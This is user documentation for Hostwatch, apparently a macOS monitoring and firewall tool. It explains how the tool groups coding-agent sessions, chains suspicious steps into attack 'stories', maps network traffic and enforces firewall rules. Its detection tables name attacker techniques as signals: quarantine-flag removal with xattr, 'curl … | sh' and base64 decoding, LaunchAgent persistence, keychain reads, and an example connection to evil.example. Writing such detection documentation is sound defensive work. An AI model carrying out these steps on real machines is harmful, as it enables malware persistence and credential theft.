Mark a few patterns yourself and Claude suggests rules that decide similar ones for you. Each rule is checked against
your own decisions, and nothing changes until you approve it.

How to use it:

1. Mark a few patterns yourself.
2. Click **Suggest Rules…** (Patterns ▸ Rules ▸ Learned rules).
3. Review the proposals that pass the checks. **Approve** applies a rule. **Reject** drops it.

Approved rules are saved in `rules.json`. Suggesting rules needs Claude, so it's disabled when the engine is *Apple
On-Device*.

**What is sent:**

- your decisions (patterns *you* marked), with secrets masked
- your existing rules
- the story chains you muted and the signs you marked *Not a Threat*.

Claude's own verdicts are deliberately not used, so rules don't amplify the AI.

Your **Safe** decisions are sent only for **regular** patterns: seen at least 5 times, the first and last time at
least an hour apart. A Safe rule stops questions for good, so it must stand on behaviour that keeps happening.
Dangerous and Suspicious decisions are always sent, because something that ran once may be exactly what to catch
again.

**What comes back:** up to 8 rules. Each has a kind (exec/net/file/any), a program and a pattern (`*` and `?` as
wildcards, case-insensitive) and an action (Safe/Suspicious/Dangerous), with a short rationale.

Every proposal is checked on your Mac before you see it:

| Check | Effect |
|-------|--------|
| matches one of your decisions with a different status | **refused** (conflict) |
| program and pattern both name fewer than 4 letters/digits | **refused** (too general) |
| matches no pattern, or > 25% of all patterns (with ≥ 200 patterns) | **refused** |
| based on none of your decisions | warning |
| a Safe rule covering New high-risk patterns | warning (shows how many) |
| a Safe rule covering an interpreter or shell broadly (program or pattern < 4 letters) | **refused** |
| a Safe rule whose matching decisions are all on patterns seen < 5 times or within an hour | **refused** (not regular) |

**While it runs:** **Needs You** shows a progress card with how many of your decisions were sent, a live timer and
**Cancel**. The Patterns tab reads *Patterns (…)*. Afterwards a result line says how many proposals came back and how
many passed the checks, or why none did.

**Precedence**, from strongest to weakest:

1. your markings and the baseline
2. your rules
3. Claude/on-device verdicts
4. automatic routine.

A rule's verdict counts as yours. It satisfies *Only New (not reviewed)*, and a Safe rule removes matching steps
from Stories.

**Each rule keeps checking itself.** At approval, a rule stores the decisions it must keep matching (examples) and
those it must never match (all your other decisions). It is re-checked at launch and whenever you mark something.

- **Paused:** if it now matches a counter-example, loses an example, or contradicts any of your decisions, it is
  **paused** with the reason.
- **Resume or delete:** it stays paused until you resume it (if it passes again) or delete it.
- **Effect:** patterns a paused or deleted rule had classified go back to their own state.

:::

### Connects the dots

One event rarely means much on its own. Hostwatch links related ones into a story.

#### AI sessions: what Claude Code did

A coding agent such as Claude Code, Codex or Gemini CLI starts many other processes: shells, `git`, builds, `curl`. Hostwatch follows each agent and everything it starts as one session, so you see what that session did.

- **Events ▸ Group:** choose *By AI Session* for one band per session, with its events under it.
- **The band:** shows the maker's mark, the topic, project, branch and duration. *Only this session* filters the list to it.
- **Running Now and Patterns:** group the same way. On Patterns, a band offers *Mark all Safe…* for everything the session did.
- **Elsewhere:** an agent's events carry its maker's mark. Network destinations a session reached carry a *via Claude · MyApp* tag.
- **Time Travel:** sessions are rebuilt from history, so yesterday's sessions group too.

::: details

A coding agent (Claude Code, the Cursor agent, Codex, Gemini CLI) is one process that starts many others: shells,
`git`, builds, `curl`. Hostwatch follows each agent process and its whole tree as one **session**, so you can see
what one session did, not just what `zsh` or `git` did in general.

- **Events ▸ Group:** *No Groups*, *By Process* or *By AI Session*, next to the Show buttons. *By AI Session* gives one
  row per session with its events under it, the rest under *No AI session*. A session row is a band across the
  list, the way `claude --resume` lists sessions. It shows the maker's mark, the topic, then *MyApp · main · 12 min ·
  5 conn*. On the right are *Only this session* (the list keeps only that tree, *All sessions* takes it off),
  *Patterns*, the worst status among its events and their count. Groups open when shown (one you fold stays folded
  while the window is open). Right-click a band for the same actions and the Claude session id.
- **The maker's mark:** a small mark of the agent's maker drawn by Hostwatch: Anthropic's logomark for Claude Code,
  OpenAI's knot for Codex, Google's four-colour G for Gemini CLI, a cube for the Cursor agent. It appears on session
  bands and next to the kind of an agent's event.
- **The topic:** Claude Code's title for the session (or a title you set yourself, which wins), else the first
  prompt, else the project folder. The branch comes from the same place. Claude titles a session a few turns in, so
  Hostwatch keeps looking until it finds the title.
- **Finding the topic:** with the Claude Code guard on, the guard tells Hostwatch which transcript belongs to the
  session. Without it, Hostwatch finds the transcript under `~/.claude/projects/` (in a folder named after the working
  directory) that started with the session. A session with no topic yet is named by where and when it started
  (*Claude in ~, 16:24*).
- **How events are matched:** by process lineage at the moment each event arrives. A child that detaches and is
  adopted by `launchd` keeps its session. An agent started by an agent (a sub-agent) is part of the outer session.
  Claude Code's own helper processes aren't sessions.
- **Agents already running when Hostwatch starts** are picked up from the process list (once a minute, or every few
  seconds while Running Now is open).
- **Running Now ▸ Group:** the same control groups the running processes under their parent process (*By
  Process*) or under the AI session they belong to (*By AI Session*). CPU, memory, threads and writes are added up
  per group, and the PID column shows the count of processes.
- **Patterns ▸ Group ▸ By AI Session:** one band per session with the patterns it produced under it, the rest under
  *No AI session*. The band offers *Mark all Safe…* (after asking) for everything the session did so far.
- **Everywhere else:** in the Events table an agent's event carries the maker's mark next to its kind, with the
  session in the tooltip. A destination on the Network tab that a session reached carries a *via Claude · MyApp* tag.
  A story that happened inside a session starts with its name. In Time Travel, sessions are rebuilt from the recorded
  process starts, so the grouping works for yesterday's sessions too.
- **For Claude:** the MCP tool `agent_sessions` lists them, and `trace_process` with a session's pid shows what it did.
  The list is saved in `agent-sessions.json` while Hostwatch runs.

:::

#### Stories: chains, not single events

Attacks are rarely one event. Hostwatch links small, harmless-looking steps of one program and its children (a download, a shell, a new login item) into one story, and warns you when they add up.

![A Dangerous story: a quarantine flag removed, cookies read, a launch agent written and connections to new servers, joined into one chain.](../images/site/story.webp)

Each suspicious step has a weight, such as 4 for an autostart write. Weights add up per program and its children over 15 minutes. A story needs at least two steps, a score of 5 and a strong step. It turns Dangerous at 8.

- **Where you see it:** a pinned banner atop the HUD, the *Stories* tab and a sound.
- **Ask AI:** sends the whole chain.
- **Not a Threat:** the story goes, and its exact signs never count again.
- **Your Safe marks:** patterns you marked Safe never feed stories.

::: details

Attacks are rarely one event. Hostwatch links small, harmless-looking steps of one program and its children (a
download, a shell, a new login item) into one story, and warns you when they add up.

Hostwatch tags suspicious **stages** and adds up their weights per **process tree** over a 15-minute window. A
process tree is one program and the processes it started.

| Stage | Example | Weight |
|-------|---------|--------|
| Download | write into `~/Downloads`, `/Users/Shared` | 1 |
| Quarantine removed | `xattr -d com.apple.quarantine …` or `xattr -c(r) …` (not `-p`/`-l`) | 3 |
| Ran downloaded/temp file | exec from Downloads, temp, `/Users/Shared`, volumes | 2 |
| App spawned shell | Slack/Office/a browser starting `sh`, `python`, `osascript` | 3 |
| System tool | `curl`, `nc`, `osascript`, `base64`, `security`, `launchctl` … | 1 |
| Encoded/piped command | `curl … \| sh`, `base64 -d`, `osascript -e`, `python -c` code that decodes, runs something or goes online (not one reading JSON) | 3 |
| Autostart write | LaunchAgents/Daemons, login items, shell rc files | 4 |
| Credential access | keychains, SSH/cloud keys, browser stores, `security find-generic-password` (unless a trusted signed parent reads its own item, or a tool reads its own sign-in: `aws` in `~/.aws`, `kubectl` in `~/.kube`, `gcloud`, `az`, `gh`, `docker`) | 3 |
| Outbound connection | to a public IP/host. Shown in the chain, never counted | 0 |
| Unsigned download ran | unsigned/ad-hoc code, quarantined or in a download/temp folder | 3 |
| Binary replaced | a known path whose signer changed (see Code signing) | 5 |
| New domain | first contact with a domain after the baseline (see New domains). Not for web browsers: reaching new domains is what browsing is | 2 |
| Beaconing | steady-interval contacts from an untrusted program or to a raw IP/new domain | 3 |
| Raw-IP connection | public IP, unusual port, no DNS answer, untrusted program | 2 |
| On a blocklist | a HaGeZi match, or an address-only match other than Feodo Tracker's (see Threat lists) | 3 |
| Known malware | a malware tracker's exact domain, a Feodo Tracker address, or a known malware file | 8 |

**Where you see stories:**

- **Banner:** a pinned banner at the top of the HUD. Double-click it to open it.
- **Stories tab:** the full timeline. **Ask AI** sends the whole chain.
- **Sound:** a sound plays when a story first fires.
- **Menu:** **Stories** in the menu.

**What you can do in a story:**

- **Not a Threat:** the story goes, and its exact signs never count again: this program with this destination, folder
  or command. The same program doing anything else, or another program doing this, still counts. Settings ▸
  Detection ▸ *Marked not a threat* forgets them all.
- **Delete:** the trash button deletes it.
- **Related:** *Possibly related (within 30 min, no direct link)* lists stories that may belong to the same attack.

**When a story fires:**

- **Two signs from two events:** one event is one piece of evidence, however many stages it shows. A listed
  connection is not also a second sign by being a connection.
- **Normal trees:** at least two stages, score ≥ 5, and a strong stage (quarantine removal, encoded command,
  autostart, credentials) or an app spawning a shell.
- **Your own terminal/IDE:** trees started there need score ≥ 6 with a strong stage. So `go run` from `$TMPDIR` plus
  `curl` stays quiet.
- **Dangerous:** at score ≥ 8, or autostart + network, or quarantine removal + running the file.
- **Everyday signs don't count:** a pattern seen for three days or more and at least ten times is everyday on this
  Mac, unless it is in doubt. In doubt means Suspicious, Dangerous or sent back to you. Its weaker signs are shown in
  the chain as *Everyday on this Mac, not counted*. Threat matches, swapped or unsigned binaries, autostart writes
  and quarantine removal always count.
- **Once a day:** the same threat-list match for the same program joins the story already told that day, quietly.

**How trees are formed:** each app action, launchd job, or command typed in a terminal is its own tree. Its children
stay together. A file written by one tree and then run (or un-quarantined) by another joins the stories. Browser
`.crdownload` files are matched too, e.g. *Google Chrome → xattr → Cleaner*: download · quarantine removed · ran it ·
LaunchAgent · beacon.

**Your Safe marks:** patterns **you** marked Safe never feed stories. Claude/baseline verdicts do, because they judged
one step alone.

**Command lines:** new processes carry their **command line**, shown in the Activity list and given to Claude.
Secrets like tokens, passwords and URL credentials are masked.

:::

#### Story window

Double-click a story (or *Show Chain*) to read it like a timeline: what ran, what it did, and why each step counts.

- **Each step:** its time, its stage and one sentence such as "sh started curl", with the command line and why it counts.
- **Lineage:** a child process is indented below its parent. A tree lists the processes with their signers.
- **All activity:** adds, dimmed, everything those processes did from a minute before to two minutes after.
- **Per step:** double-click or right-click to ask AI, show it in the timeline, or copy it.
- **At the bottom:** *Ask AI About This Story*, *Show in Timeline*, *Dismiss* and *Not a Threat*.

::: details

Double-click a story (or **Show Chain**) to read it like a timeline: what ran, what it did, and why each step counts.

- **Each step** shows its time, its stage (coloured for strong stages) and one sentence, such as "sh started curl",
  "curl connected to evil.example:443" or "sh wrote ~/Library/LaunchAgents/x.plist". It also shows the command line
  or address, and why it counts.
- **Lineage:** steps are indented by process lineage, so a child runs below its parent. A *Processes in this chain*
  tree lists them with their signers.
- **All activity** adds everything those processes did from a minute before to two minutes after the story. It comes
  from history, or from what's still in memory when history is off. These events are dimmed between the suspicious
  steps.
- **Per step:** double-click or right-click a step to ask AI about it, show it in the timeline, or copy it.
- **At the bottom:** *Ask AI About This Story*, *Show in Timeline*, *Dismiss* and *Not a Threat*.

:::

### Watches the network

Every connection and domain, and a firewall that can ask before anything new goes out.

#### Network: new domains

Every website and server your apps talk to, in one list. A domain your Mac has never contacted before is marked new.

Hostwatch lists each domain by the name someone registers, so `edge.slack.com` shows as `slack.com`. The first hour after first launch is a learning period. End it early with *End Learning Now* on the Network tab.

- **New domain:** for 1 hour its connections carry a purple **NEW DOMAIN** badge and add a stage to Stories.
- **Network tab:** open it with ⌘5. It is one timeline of destinations, newest first.
- **Block or Allow:** open a row to decide for the programs that connected.
- **Block for an App:** right-click a domain to stop one app reaching just that domain.
- **Forget:** the domain is new again and its firewall answer is reset.

::: details

Every website and server your apps talk to, in one list. A domain your Mac has never contacted before is marked new.

Hostwatch keeps an inventory of every **registrable domain** your programs connect to. That is the name someone
registers, so `edge.slack.com` is listed as `slack.com`. For each domain it records first and last seen, the connection
count, the hostnames and the programs. The list is saved in `~/Library/Application Support/Hostwatch/domains.json`.

- **Counted:** hostnames confirmed by DNS, or named on the command line (inferred connections).
- **Not counted:** reverse-DNS provider names, IP-only connections, `.local`/`.arpa` names, and macOS system daemons.
  The daemons talk to Apple constantly.

**How Hostwatch learns what's normal.** On first launch, every domain in recorded history counts as known. The next
**hour** is a learning period. To stop it early, use Network tab → *End Learning Now* (or *End Now* in Settings ▸
Detection).

Some domains are not learned, even during learning. A domain first reached by unsigned, ad-hoc or quarantined code, or
by a program in Downloads / Shared / a volume, stays new.

**What happens with a new domain.** A domain first contacted after this baseline is new. For **1 hour**, its
connections carry a purple **NEW DOMAIN** badge in the HUD and the Events list. During that time they:

- **Pass filters:** they pass *Only Important* and *Only New*.
- **Feed Stories:** they add a **New domain** stage (weight 2) to Stories. For example, *Slack → sh → curl* fetching
  from a never-seen domain is Dangerous.

**The Network tab.** Open it with ⌘5, or *Network* in the menu, which shows a badge. It is one timeline of
destinations, newest first. Each row is a domain, or an address without a name.

- **Columns:** Last Seen · Destination · Firewall · Domain · Programs · Connections · First Seen. Every column sorts.
- **Domain status:** New, Seen, Known, Baseline, or on a threat list.
- **Firewall:** what the firewall does there. Passes, Asks or Would ask, Blocks or Would block, Blocked by you,
  Waiting for you.
- **Waiting connections:** connections held in Ask wait in a strip on top.
- **Filters:** All, New Domains (first seen in the last 24 h), Blocked & Undecided. The filter you picked is
  remembered.

Open a row to see the programs that connected, with **Block** / **Allow**. These mark the pattern, as in Patterns. On a
blocked destination you get **Allow Instead**, and **Show Program in Finder** takes you to the program.

**On a threat list.** A destination a threat list names is blocked whatever you decided, and says *On a threat list*
with the list's reason. Shared hosts (GitHub's raw files, cloud storage) are sometimes listed for one bad file.
*Allow Anyway…* asks once, explains the risk, and then lets that one program reach that domain. It is an Allow on
the program's card in *Network Firewall ▸ App rules*. *Undo Allow Anyway* takes it back.

Right-click a row to **Mark Known** or mark as not known, to Block or Allow, to copy, or to **Forget** the domain.

**Block one domain for one app.** Block and Allow decide the connection's pattern, and an ordinary app has one pattern
for the whole web (`TCP internet:443`): blocking it stops the app everywhere. To stop an app reaching just one domain,
right-click the domain ▸ *Block for an App* and pick the app. The apps that reached it are listed.

Or right-click one of its connections ▸ *Block example.com for Slack*. The rule covers the domain's hosts
(`api.example.com` counts under `example.com`). It comes before any pattern status, so a Safe pattern doesn't let it
through, and it shows as *Blocked by you* with an **Unblock** button. It stops connections in Ask and Strict. In Watch
it shows what it would block. A connection already open finishes, and one let through in the last five minutes may
pass until that answer runs out.

**Forget** does three things:

1. The domain is new again next time.
2. Its connections leave the firewall list.
3. The Allow or Block you gave them in the firewall (question, Network tab) is reset, so they're asked about again.

Decisions made in Patterns stay. A firewall decision is per pattern, so other destinations of that pattern are asked
again too.

:::

#### Network map: who reaches this Mac

The Network tab opens on its **Map**, a picture of the same connections. It also shows what the list can't: who tried to reach this Mac.

![The network map: a device on the home network scanning this Mac's ports, the programs going out and their destinations.](../images/site/network.webp)

Switch with *Map | List* at the top left.

- **Four columns:** Reaching this Mac, This Mac, Way out (Wi-Fi, Ethernet or a VPN) and Destinations.
- **Lines:** thicker for more connections. Grey is allowed, red dashed is blocked, orange is new in the last day.
- **Select anything:** the rest dims so you can follow its flow. The details panel on the right shows what you picked.
- **Filters:** Everything, Going Out, Coming In or Your Network, over the last hour, today or 7 days.
- **Time Travel:** press ⌥⌘T and the map follows the playhead to the moment you picked.

::: details

The Network tab opens on its **Map** (the *Map | List* switch at the top left, which remembers your choice). It draws the same connections as a picture, with what
the list can't show: who tried to reach this Mac.

- **Four columns, left to right:**
  - **Reaching this Mac:** devices on your network (the router, phones, computers) and addresses on the internet that
    tried to connect.
  - **This Mac:** programs listening to the network, with *All networks* in orange when anyone on a network this Mac
    joins can reach them, then the programs going out.
  - **Way out:** Wi-Fi or Ethernet through the router, a VPN, or your network directly. A VPN that carries only some
    destinations (a split tunnel to a company's 10.x network) is its own way out, and those addresses are destinations
    behind it, not devices on your network.
  - **Destinations:** grouped by domain, blocked and new ones always in view.
- **Lines:** thicker for more connections. Grey is allowed, red dashed is blocked or refused, orange is new in the last
  day. Every state also has a word or badge.
- **Every connection out** is drawn, allowed or not: a connection to a device on your network (`ssh` to a server at
  home) ends at that device, by name and address.
- **What each device is:** its maker comes from the first half of its hardware address (IEEE's public registry,
  shipped with Hostwatch, never looked up online). Its model and name come from what it announces on your network
  (Bonjour: "iPhone", "MacBook Pro", "Apple TV", a printer's model, a Chromecast). Phones use a private, made-up
  hardware address per network, which has no maker. Their announcement still names them.
- **Select anything** to dim the rest and follow its flow: a destination shows the programs that reached it (even ones
  folded into "and 18 more") and the way out each used. A program shows its own destinations, a way out its programs
  and destinations. Only the busiest that fit are drawn, the rest fold into "and N more", and the details panel lists
  them all. Click an empty spot to clear the selection.
- **Filters:** Everything, Going Out, Coming In, Your Network. **Range:** Last Hour, Today, Last 7 Days.
- **Show more:** a column shows its first few, and more when the window is taller. Click *and 12 more devices* (or
  programs, destinations, addresses) and the map makes way for all of them in a table. The table has each one's
  address, connections and status, the details panel beside it and the same right-click menu. The window's search
  filters it, and *Map* goes back. Each way out always keeps its busiest destinations in view, so a VPN's few
  connections never hide behind the Wi-Fi's many.
- **Details:** the panel on the right shows what you selected.
  - A device: its model, maker, all its addresses and its status. Also when it was first seen, whether its hardware
    address is private, the programs on this Mac that connected to it and its tries by port. *Mark as Mine* means it
    is never new again, a name field lets you name it, and *Forget* forgets it and its tries.
  - A program: its connections, first and last seen, its way out, and *Process Details* under the map (the panel
    Events shows: status, launch chain, Ask AI, Watch Closely). Right-click a program or a listening program ▸ *Show
    Process Details* does the same.
  - A way out: the router (maker, hardware address, network), a VPN's routes, and the destinations and programs
    through it.
  - A destination: its connections, addresses and way out.
  - A listening program: its process and who tried to reach it.
- **Time travel:** the toolbar's *Time Travel* (⌥⌘T) works on the Network tab too. It opens the same timeline at the
  bottom of the window, and the map follows the playhead: it shows the hours around the moment you picked, by the
  hour. The way out is drawn with today's routes. *Show: New* (next to *Show: All*, each with its count, as on the
  Events tab) keeps what wasn't there in the 7 days before: new devices, fresh connections and first tries.

:::

#### Blocking from the network map

Right-click anything on the map to block it. Everything you block is listed in one place, each with its way to unblock.

- **A device or an address:** *Block This Device* stops everything from it and to it. The router can't be blocked.
- **A listening program:** *Block Other Machines from Port 8000*. This Mac can still reach it.
- **A program:** *Block Safari's Connections* marks its connections' patterns blocked.
- **A domain:** *Block example.com* blocks it for any program.

Program and domain blocks stop connections in Ask or Strict. In Watch the map only shows what it would block. Find all your blocks in *Protection ▸ Network*.

::: details

Right-click anything on the map to block it.

- **Block from the map:** right-click anything.
  - **A device or an address:** *Block This Device* stops everything from it and to it, whatever the firewall's mode.
    A device is blocked by whatever address it has on the network it's on. The router can't be blocked: that would cut
    this Mac off.
  - **A listening program:** *Block Other Machines from Port 8000*. This Mac can still reach it.
  - **A program:** *Block Safari's Connections* marks its connections' patterns blocked, as Block does in the list.
  - **A domain:** *Block example.com* adds it to your destinations in Protection, blocked for any program.
  - Program and domain blocks are the firewall's, so they stop connections on Ask or Strict. On Watch the map says
    it will only show what it would block.
  - **Everything you blocked is listed in Protection ▸ Network:** domains, addresses, devices and ports in *Your
    destinations*, what one program may reach on its card in *App rules*, each with its way to unblock. *Add Domain or Address…* there adds one by
    typing it, and an address's card offers *Block both ways*.

:::

#### Networks: home, work and the ones you trust

Hostwatch knows each network by its router and gives it a profile you can trust or not. On a network you don't trust, it guards this Mac more closely.

Profiles are in *Protection ▸ Network ▸ Networks*, named after the router. Rename one "Home" or "Office". The first network Hostwatch learned on is trusted. A new one is not, and the map asks *Trust It* or *Keep Not Trusted*. On a network you don't trust:

- **Listening programs:** other machines can't reach programs listening on all networks.
- **Firewall:** it asks about new connections until you leave or trust the network.
- **Stories:** any device that tries to connect raises one.

Each can be turned off per network. The first look at a network is its baseline, so nobody there shows as new.

::: details

A network is known by its router, and each one gets a profile you can trust or not.

- **Home and work:** a network is known by its router. When the Mac moves, the map shows the devices of the network
  it is on now, whatever its range (10.x, 172.16.x, 192.168.x or a company's own). The first look at a network is its
  baseline, so arriving somewhere new doesn't mark everyone there as new. A different router at the same address
  (192.168.1.1 at home and at work) is not a *Router changed* story either. That story needs the devices around the
  router to be the same ones.
- **Networks you trust:** every network gets a profile in Protection ▸ Network ▸ *Networks*, named after its router
  (rename it "Home" or "Office"). The network Hostwatch first learned on is trusted. A new one is treated as not
  trusted, and the map asks *Trust It* or *Keep Not Trusted*. On a network you don't trust:
  - other machines can't reach programs listening on all networks (a dev server, file sharing)
  - the firewall asks about new connections, and goes back to Off or Watch when you leave or trust the network
  - any device that tries to connect raises a story
  Each can be turned off per network.

:::

#### Uploads, and who tried to connect

The map counts what each program sends, and the addresses that tried to reach this Mac. A large upload to a new destination raises a story.

- **Data Sent:** switch *Connections | Data Sent* at the top to measure lines, counts and order by bytes sent.
- **Large upload:** 100 MB or more within an hour to a destination the program first reached today. macOS's own programs never count.
- **Tried to connect:** an orange count on the Network tab shows the addresses that tried since you last looked.
- **Clearing tries:** the *Tried to Connect* menu has *Mark as Seen*, *Clear Refused Tries* and *Clear All Incoming Tries*.
- **Search:** the window's search field filters the map by name, address or port.

::: details

The map counts what each program sends, and the addresses that tried to reach this Mac.

- **Upload watch:** the map counts the bytes each program sends and receives, per destination (from macOS's own
  connection statistics, every 10 seconds). *Connections | Data Sent* at the top switches what lines, counts and
  order measure. The details panel shows each program's, destination's and device's data sent and received.
  **Large upload** is a story: 100 MB or more sent within an hour to a destination that program first reached today.
  On your network it counts only to a device that isn't yours (not marked yours, not there from the map's first
  day), and never for macOS's own programs (Time Machine, AirDrop, AirPlay). The map's first day is its baseline.
- **Who tried to connect:** the Network tab (and Network in the menu bar menu) shows an orange count of the addresses
  that tried to connect to this Mac since you last looked. The map's *Tried to Connect* menu has *Mark as Seen* (keeps
  the tries, clears the count), *Clear Refused Tries* and *Clear All Incoming Tries*. Right-click a device, an address
  or *Closed ports* ▸ *Clear Tries* for just those.
- **Search:** the window's search field filters the map by name. A program, a domain, a device's name, model or maker,
  an address or a port keeps what matches and what it connects to.

:::

#### Stories from the network map

Four things raise a story: two kinds of port scan, a new device reaching this Mac and a changed router.

- **Port scan:** one address on your network trying ten ports within a minute.
- **Port scan from this Mac:** a program on this Mac reaching 30 ports on one device, or 30 devices, within a
  minute. macOS's own programs aside.
- **New device reached this Mac:** a device first seen today reaching a program that listens.
- **Router changed:** the router's hardware address changing. A new router does this, and so does someone posing as it.

Tries from the internet are shown on the map but raise nothing, since scanners try every public address all day.

::: details

Four things raise a story: two kinds of port scan, a new device reaching this Mac and a changed router.

In detail:

- **Port scan:** one address on your network trying ten ports within a minute.
- **Port scan from this Mac:** a program on this Mac reaching 30 ports on one device, or 30 devices, within a
  minute. macOS's own programs aside.
- **New device reached this Mac:** a device first seen today reaching a program that listens.
- **Router changed:** the router's hardware address changing. A new router does this, and so does someone posing as
  it.

Tries from the internet are shown on the map but raise nothing, since scanners try every public address all day.

:::

#### The map only listens

Hostwatch never scans your network. It reads what macOS already knows and listens to what devices announce.

It counts incoming connection attempts and asks for announcements every 15 minutes, on your network only. Devices and tries are kept encrypted. Tries are kept for 7 days, devices for 30 and yours always. Devices present when Hostwatch first looked are never shown as new.

::: details

Hostwatch never scans your network.

It reads what macOS already knows (the neighbour and route tables,
listening sockets), counts incoming connection attempts, and listens to what devices announce (it asks for
announcements every 15 minutes, on your network only). The devices and tries are kept encrypted in
`network-map.json`: tries for 7 days, devices for 30, yours always. Devices present when Hostwatch first looked are
never shown as new.

:::

#### Domain details and risk score

Open a domain to see who contacted it and when, with a simple risk score and the reasons behind it.

Double-click a domain in the Network tab, or right-click ▸ *Details & Ask AI…*.

- **Risk score:** 0 to 100, with each reason and its points. Unsigned or downloaded software adds 30, a Known domain takes off 30.
- **Contacts:** hostnames, current addresses, first and last contact and recent connections. Open the first contact in Time Travel.
- **Programs:** every program that reached it, with its signer.
- **Ask AI:** Claude or on-device gives a verdict, a confidence and its own **RISK** score. You can edit the evidence first.

::: details

Open a domain to see who contacted it and when, with a simple risk score and the reasons behind it.

To open it, double-click a domain in the Network tab, or right-click ▸ *Details & Ask AI…*. The window shows the domain
with chips for New / Usual / Known, beaconing and untrusted programs.

Next comes a **local risk score (0–100)**, with each reason and its points:

| Reason | Points |
| --- | --- |
| Not usual on this Mac | +20 |
| First seen in the last 24 h (with not usual) | +10 |
| Reached by unsigned, ad-hoc, quarantined or downloaded software | +30 |
| Beaconing | +25 |
| An often-abused top-level domain, the last part of the name (.xyz, .top, .zip, …) | +15 |
| An internationalised `xn--` name | +15 |
| A random-looking (generated) name | +15 |
| Known | −30 |
| Usual (baseline) | −20 |
| Used by 3+ programs | −10 |

Below the score you see:

- the hostnames and current addresses
- first and last contact (you can open the first in Time Travel)
- the programs, with their signers
- recent connections

**Ask AI** works with Claude or on-device, with the same bar as event details. It answers with a verdict, a confidence
and its own **RISK** score. The evidence it gets is in the collapsed section, and you can edit it first.

:::

#### Beacons and raw-IP connections

Flags two habits of malware: calling home at a steady rhythm, and connecting straight to an IP address without looking up a name.

- **Beaconing:** one program contacts one destination at least 6 times, every 10 s to 1 h, with gaps that vary by at most a quarter.
- **Raw IP:** a connection to a public address on an unusual port, with no name lookup before it.

Many apps beacon for good reasons, like Slack's heartbeat. So both only count for untrusted programs or system tools such as `curl` and `python`. Beaconing also counts when the destination is a raw IP or a new domain.

The connection gets a **BEACON** or **RAW IP** badge, and a matching stage goes to Stories. Both pass *Only Important* and *Only New*.

::: details

Flags two habits of malware: calling home at a steady rhythm, and connecting straight to an IP address without looking
up a name.

**Beaconing** is one program contacting one destination (a domain, or an IP without a name) at a steady interval.
Hostwatch looks for:

- at least 6 contacts
- an average gap of 10 s–1 h
- jitter ≤ 25%, meaning the gaps vary by at most a quarter

Many apps do this legitimately, such as Slack's heartbeat every ~2 min, or telemetry. So it only counts when the
program is **untrusted or a system tool** (`curl`, `python`, …), or the destination is a **raw IP or a new domain**.
Then the connection carries **BEACON ~60s**, and a strong **Beaconing** stage goes to Stories.

A **raw-IP connection** goes straight to an address without a name lookup. Hostwatch flags it when all of these hold:

- the destination is a public IP
- the port is unusual (not 80/443/53/853/123)
- no DNS answer came before it
- the program is untrusted or a system tool

It gets a **RAW IP** badge and a **Raw-IP connection** stage in Stories.

Both signals pass *Only Important* and *Only New*.

:::

#### Firewall

Choose how strict to be: only watch, ask you about each new connection, or allow only what you've approved.

![A firewall question: node wants to connect to registry.npmjs.org.](../images/site/firewall.webp)

Pick a mode in *Protection*, on the Overview's Network card or the *Network Firewall* page. The choices are Off, Watch, Ask and Strict. The connections themselves are in the **Network** tab (⌘5).

- **Watch:** judges every connection and lists what wouldn't simply pass. It blocks nothing.
- **Ask:** something new waits, with no time limit, while a window asks you *Allow* or *Block*.
- **Strict:** something new is refused.

*Always Block* blocks that destination for that program only. *Always Allow* marks the connection's pattern Safe.

::: details

Choose how strict to be: only watch, ask you about each new connection, or allow only what you've approved.

Pick a mode in *Protection*, on the Overview's Network card or the *Network Firewall* page: **Off**, **Watch**, **Ask**
or **Strict**. The connections themselves are in the **Network** tab (⌘5), next to the domains.

- **Watch:** judges every connection and lists what wouldn't simply pass. Watch blocks nothing.
- **Ask:** something new waits, with no time limit, while a window asks you **Allow / Block**. *Always Block* blocks
  that destination (its domain, or the address when it has no name) for that program, so its other destinations are
  still judged. *Always Allow* marks the connection's pattern Safe. Unblock on the app's card is in effect at once.
- **Strict:** something new is refused.

:::

#### Firewall rules: Global rules and App rules

Your own rules on the *Network Firewall* page, for every program or for one app. They allow or block domains and addresses.

- **Global rules:** apply to every program. Their **Everywhere** card is *Firewall decides* by default, or *Block* for all but the apps you allow. Domains and addresses follow.
- **App rules:** one card per app, added with *Add App…*. Each card has its own Everywhere and its own domains and addresses.

An app's own rules win over Global rules. A change is in effect at once, and Hostwatch itself is never blocked. Rules stop connections in Ask and Strict, and Watch lists them as would block.

> [!WARNING]
> Strict refuses everything new that you haven't allowed, also while Hostwatch isn't open. Start with Watch to see what it would block.

::: details

The *Network Firewall* page has your rules in two sections built the same way.

- **Global rules** are for every program. The section is tinted light blue, with a globe beside its name. Its first card, **Everywhere**, covers every destination, your network too:
  **Firewall decides** (the default) or **Block**, which blocks every program's traffic but the apps you allow
  everywhere. Below it, specific domains (their subdomains too) and addresses, each **Firewall decides**, **Allow** or
  **Block**.
- **App rules** has one card per app. *Add App…* picks an app (it covers every program inside it) or a command-line
  program. A card has its own **Everywhere** (Firewall decides, Allow or Block) and its own domains and addresses,
  each Allow or Block. Click a card's bar to open or close it: closed, it reads like "Blocked everywhere · 2 allowed".
  *Always Block* and *Allow Anyway* in a firewall question add the destination to the app's card, Block or Allow.
  The card also lists the program's connection patterns you blocked (Suspicious or Dangerous, with the port and who
  did it, each with *Unblock*) and the destinations you asked to be asked about again. A program with only those
  still gets a card. Removing a card takes all of it back.

The first rule that decides wins:
1. The app's own domains and addresses, the most specific one.
2. The app's Everywhere ▸ Block, your network too.
3. The global domains and addresses.
4. The app's Everywhere ▸ Allow. A threat list still blocks it unless you chose *Allow Anyway* for that domain.
5. The global Everywhere ▸ Block.

So an app's own rules win over Global rules. But an app you allow everywhere still meets a domain the Global rules
block, and an app you block everywhere still reaches what its own card allows. Like every firewall rule, they stop
connections in Ask and Strict, and Watch lists them as would block. A change is in effect at once: a connection
already open finishes. Hostwatch itself is never blocked. Program exceptions on the global cards from older versions
moved to the apps' cards.

> [!WARNING]
> Strict refuses everything new that you haven't allowed, also while Hostwatch isn't open. Start with Watch to see
> what it would block.

:::

#### How a connection is judged

Watch decides for every TCP and UDP connection whether it would pass, be blocked or be asked about. The first rule that matches wins.

1. Hostwatch itself passes.
2. A program you block Everywhere is blocked.
3. The local network passes.
4. A known malware address, or a pattern marked Suspicious or Dangerous, is blocked.
5. Safe passes. Then high-risk is blocked, and routine software or sealed macOS programs pass.
6. Anything else new is asked about.

The Network tab lists what wouldn't simply pass, for the last 7 days. *Allow* and *Block* there mark the pattern Safe or Suspicious.

::: details

Watch judges every TCP and UDP connection Hostwatch sees. The first rule that matches
wins:

